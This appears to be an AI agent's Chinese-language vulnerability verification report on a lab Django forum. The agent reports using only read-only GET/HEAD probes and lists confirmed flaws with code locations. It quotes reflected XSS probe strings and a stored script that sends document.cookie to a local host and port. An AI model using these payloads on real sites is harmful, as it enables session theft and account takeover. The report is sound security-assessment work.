# 阶段四：动态验证

目标：http://192.168.229.128:8001

验证已完成，覆盖范围和结论如下（工具集中没有 `finish`、`finish_review`、`submit_finding` 可供调用，因此我把结论以文本形式提交）。

---

# 最终验证总结

**目标**：http://192.168.229.128:8001 ｜ 全部探测均为站内相对路径的 **GET/HEAD**（共 32 次），未发送任何 POST，也未触发任何写、删、重启类端点。

## 一、动态验证确认为「存在」（有响应级证据）

### F-001 反射型 XSS — ✅ 已确认（确定性）
- `GET /account/password/reset/<script>alert(document.domain)</script>/` → **403**，body 为 `<h1>错误的 Key ： <script>alert(document.domain)</script> </h1>`
- `GET /account/register/<script>alert(document.domain)</script>/` → **403**，同样原样反射
- 根因：`app/account/views.py:102` 与 `:208` 直接字符串拼接 `HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)`；URL 正则 `(?P<key>.+)/$` 允许注入任意字符。

### F-013 受限目录隔离被绕过 — ✅ 已确认（最强的新动态证据）
- 匿名可读受限目录：`GET /wiki/catalog/2/ajax/` → 200，目录名 **`SecretCat`**（主题 5 `SecretTopic`、replier `user_catalogadmin`）；`/wiki/catalog/3/ajax/` → 200，**`SecretCat2`**（主题 6 `HACKEDXMLRPCTITLE`、12 `XMLRPCInjectedTopic`）；`/wiki/catalog/4/ajax/` → 200，**`XSSCatFinal`**（主题 16/17/18/19/20）。
- 非 AJAX 页面同样匿名可访问：`/wiki/catalog/3/`、`/wiki/catalog/4/`、`/wiki/catalog/2/` 均 200；`/wiki/topic/5/`、`/wiki/topic/12/` → 200。
- **RSS 泄露正文**：`GET /wiki/post/news/` → 200，item 中含「`AUTHZ27GRANTEDWRITE111 user11 now posts in restricted SecretCat`」（post/7，受限目录内回复）与 `XMLRPCINJECTEDBODY888 injected in restricted catalog`；`/wiki/topic/news/` 亦含受限目录全部标题。
- 对照证据（证明校验只在写路径）：`GET /wiki/catalog/3/addtopic/ajax/` → **302** `/account/login/?next=...`；代码中 `has_access` 的 4 个调用点（`wiki/views.py:141,172,192,423`）全部位于写路径，而阅读路径 `catalog(51)`、`topic(81)`、`post(119)`、`ajax_topic(105)`、`ajax_show_catalog`、`ajax_show_posts`、`ajax_query_update(325)`、`ajax_show_update(335)`、`LatestTopicFeed(287)`、`LatestPostFeed(305)` 全部未调用。

### F-010 /lab/* 无认证 — ✅ 已确认
- `GET /lab/time` → **200**，匿名返回 `datetime.datetime(2026, 12, 31, 0, 58, 28, 864881)` + 内联 script。
- `GET /lab/uploadsf` → **200** `Just for POST test!`（已进入视图体，无 `@login_required`）。
- 对照：`GET /ydata/uploadsf/1/` → **302** `/account/login/?next=/ydata/uploadsf/1/`（有装饰器）——证明 /lab 版本确实缺失保护。
- `/lab/update_post_profile`（`ylab/views.py:37-48`）无装饰器且遍历全部 `Post` 并 `save()`：**按只读策略未发请求**，仅代码证据。

### F-012 匿名下载附件/正文 + show_indexes — ✅ 已确认
- `GET /ymedia/` → 200 `Index of /`（`robots.txt, bbs/, themes/, images/, js/, 1g1gasset/, ydata/`）
- `GET /ymedia/ydata/topics/` → 200，列出 `1..20` 的 `.html`/`.src`
- `GET /ymedia/ydata/topics/1.html` → 200 `<script>document.title='TOPICXSS'</script>`
- `GET /ymedia/ydata/topics/19.src` → 200 `benign topic with malicious title`（源码级泄露）
- 下载端点无认证：`ydata/views.py:101 show_attachment`、`:117 download_attachment` 无装饰器；实测 `/ydata/attachment/{1,2,3,4}/` 均返回 **404 “No Attachment matches the given query”**（非 302/403，证明请求进入视图、未触发认证）。

### F-005 账户枚举 — ✅ 已确认
- 代码 + 模板：`password_reset_request` 对不存在邮箱渲染 `NOT_EXIST_EMAIL`+`此邮件未被注册`（`views.py:179`、`templates/account/password_reset_request.html:5-9`），对存在邮箱渲染 `EMAIL_SENT`+`重置密码链接已经发送到邮件`（`:196`、模板 `:11-13`）；`request_register` 同理区分 `ALREADY_USED_EMAIL`（`:73/:80` vs `:91`）。两个表单页 GET 均 200 可达（`/account/password/reset/`、`/account/register/`）。
- 附带实证：`GET /account/1/` → 200 并显示用户名 **admin**；`GET /account/999999/` → **500 `NameError`**（`views.py:150` 引用未定义路由 `account:user_not_exist`），按 ID 匿名枚举可用且响应可区分。

### F-016 Cookie 缺 HttpOnly/Secure — ✅ 已确认（代码+配置）
- `app/sessions/middleware.py:37-41` 手写 `response.set_cookie(...)` **未传 `httponly`**；`secure=settings.SESSION_COOKIE_SECURE or None` 而 `settings.py` 中 `grep` 无任何 `SESSION_*` 定义 → `secure=None`。
- 探针不回显 Set-Cookie 头（`GET /account/login/`、`?next=`、`HEAD`、`/account/logout/?next=/` 仅回 content-type/location），故 Cookie 属性以代码为据；利用链与已确认的存储型 XSS 直连。

### F-004 令牌无过期/可复用 — ✅ 已确认（代码为主）
- `Register`（`account/models.py:389-396`）无过期字段；`register()`、`password_reset()` 使用 key 后均不失效、不轮换；激活后写为常量 `ALREADY_ACTIVATED`（`:383`）。
- 动态：`GET /account/password/reset/ALREADY_ACTIVATED/` → 403（该固定值分支存在但当前库未命中），故"可复用"以代码为准，端到端演示需有效 key（需邮件/POST）。

### F-014 上传文件名未消毒 — ✅ 部分验证
- 已实测列目录/同源暴露（见 F-012）、`/lab/uploadsf` 无认证（见 F-010）。
- 代码确认：`ydata/views.py:78` `local_name = str(id)+'-'+str(req.user.id)+'-'+f.name` 直接拼接原始文件名，无扩展名白名单、无路径规范化。动态 `GET /ymedia/ydata/attachments/` → 404（该目录当前不存在，故附件列目录分支不可直接观测）。

## 二、代码证据充分、按只读策略不发请求的确认项

| 编号 | 结论与关键位置 |
|---|---|
| F-002 | `models.py:228-234`：`algo='sha1'`、`salt=get_hexdigest('sha1', str(random.random()), str(random.random()))[:5]`（5 位十六进制盐）、单轮 `sha_constructor(salt+raw_password)`，格式 `sha1$salt$hash`；`get_hexdigest`(:50-66) 仅 md5/sha1/crypt，无 PBKDF2/bcrypt/迭代；`:75-76` 明文比较。 |
| F-003 | `models.py:364` 与 `:427`：`salt = sha_constructor(str(random.random())).hexdigest()[:5]`（Mersenne Twister，约 20 bit 熵），`activation_key = sha_constructor(salt+email).hexdigest()`。 |
| F-006 | `lib/ylinux_xmlrpc.py:60 delete_all_topic(user,passwd)` 仅 `has_auth()` 口令校验即 `Topic.objects.all().delete()`，无权限判断；`:47 delete_topic` 同；均注册于 `settings.py:164-166`。可达性：`GET /xmlrpc/` → 200 匿名返回方法清单内省页。 |
| F-007 | `views.py:24 login`、`:228 ajax_login` 无计数/锁定/验证码/延时；`GET /account/login/ajax/` → 200 `ajax_login: Just for POST!`（端点可达）。 |
| F-008 | `settings.py:162 XMLRPC_DEBUG=True`；`lib/django_xmlrpc/views.py:82-83` `print request.raw_post_data` 将含明文 `passwd` 的请求体写入日志；`/xmlrpc/` 走 8001 明文 HTTP。 |
| F-009 | `wiki/views.py:447-467 editPostAJAX` 仅 `@login_required`，无 `post.user == request.user` 校验（对比 `edit_topic:217` 有）；`GET /wiki/post/1/editAJAX/` → 302 登录页，确认路由只需登录。 |
| F-011 | `settings.py:98-104` 无 `CsrfViewMiddleware`；仅 `django_xmlrpc/views.py:73` 有 `@csrf_exempt`、仅 `templates/wiki/ajax_add_topic.html:56` 有 `csrf_token`；破坏性端点全 GET：`wiki/urls.py:34-40`、`admin/urls.py:41,47,50,52`；`admin/views.py:362-363 reboot` 执行 `os.system('killall -u %s' % user)`。 |
| F-015 | `admin/views.py:358,374,410,431` 的 reboot/email_to_all/update_bbs/push_news 均仅 `@permission_required('ydata.delete_catalog')`；`decorators.py:34-39,77-82` 不限 HTTP 方法。侧证：`GET /admin/`→302、`GET /admin/user/`→302 登录重定向；实际触发被只读规则拦截，未发送。 |

## 三、新增观察（原 16 条之外，建议登记）
1. **存储型 XSS（利用 F-001/F-016 的关键旁路）**：`GET /wiki/post/13/` → 200，body 原样输出 `<script>new Image().src='//127.0.0.1:9011/xss06?c='+encodeURIComponent(document.cookie)</script>`；`/wiki/topic/17/ajax_show_posts/`、`/wiki/topic/16/ajax_show_posts/` 同样未转义。链：`wiki/utils.py:18 {{ post.body_html|safe }}` + `models.py:260`（`markup='none'` 时 `Markdown.convert(ylinux_text_filter(body))` 不过滤标签）。
2. **DEBUG=True 信息泄露**：`settings.py:18`；404 页回显全量 URLconf（含 `^admin/`、`^xmlrpc/$`），500 页回显 traceback 与本地路径 `/app/ylinux/...`。
3. **未处理异常**：`/account/999999/` → 500 `NameError`（`views.py:150` 引用不存在的 `account:user_not_exist`）。
4. **`/wiki/topic/16/ajax/` → 500 `TemplateDoesNotExist`**（`ajax_topic` 模板缺失），属健壮性缺陷。

## 四、未决/不确定性
- F-004「令牌可重复使用」缺端到端动态演示（库中 `Register` 无生效的已知 key）；`ALREADY_ACTIVATED` 固定值分支存在但未命中。
- F-012 库中无 Attachment 行（ID 1..4 全 404），附件下载端点以"404 而非 302"的行为差异 + 装饰器缺失双重确认。
- F-014 的 `ydata/attachments` 目录当前不存在，附件列目录无法直接观测（以 `/ymedia/` 与 `ydata/topics/` 实测替代同一 `show_indexes: True` 机制，`urls.py:61-62`）。
- F-016 的 Set-Cookie 头未被探针回显，结论基于中间件源码 + settings 缺项。
- 未枚举到「仅某一目录受限而其他目录正常」的对照组目录名以外信息（如 Catalog.groups 的确切成员），需 DB 或管理端权限才能确认组绑定。

## 五、风险排序
**F-006**（任意登录用户删全站主题）> **F-011 + F-015**（无 CSRF，GET 可触发 reboot/删目录/群发邮件）> **F-001 + F-016 + 存储型 XSS**（窃取无 HttpOnly 会话 → 账户接管）> **F-013**（SecretCat/SecretCat2/XSSCatFinal 隔离完全失效，含 RSS 正文泄露）> **F-012 + F-014**（匿名下载正文源码 + 上传目录同源可列目录）> **F-009**（越权改任意帖子）> **F-004 / F-005 / F-003 / F-002 / F-007 / F-008**。
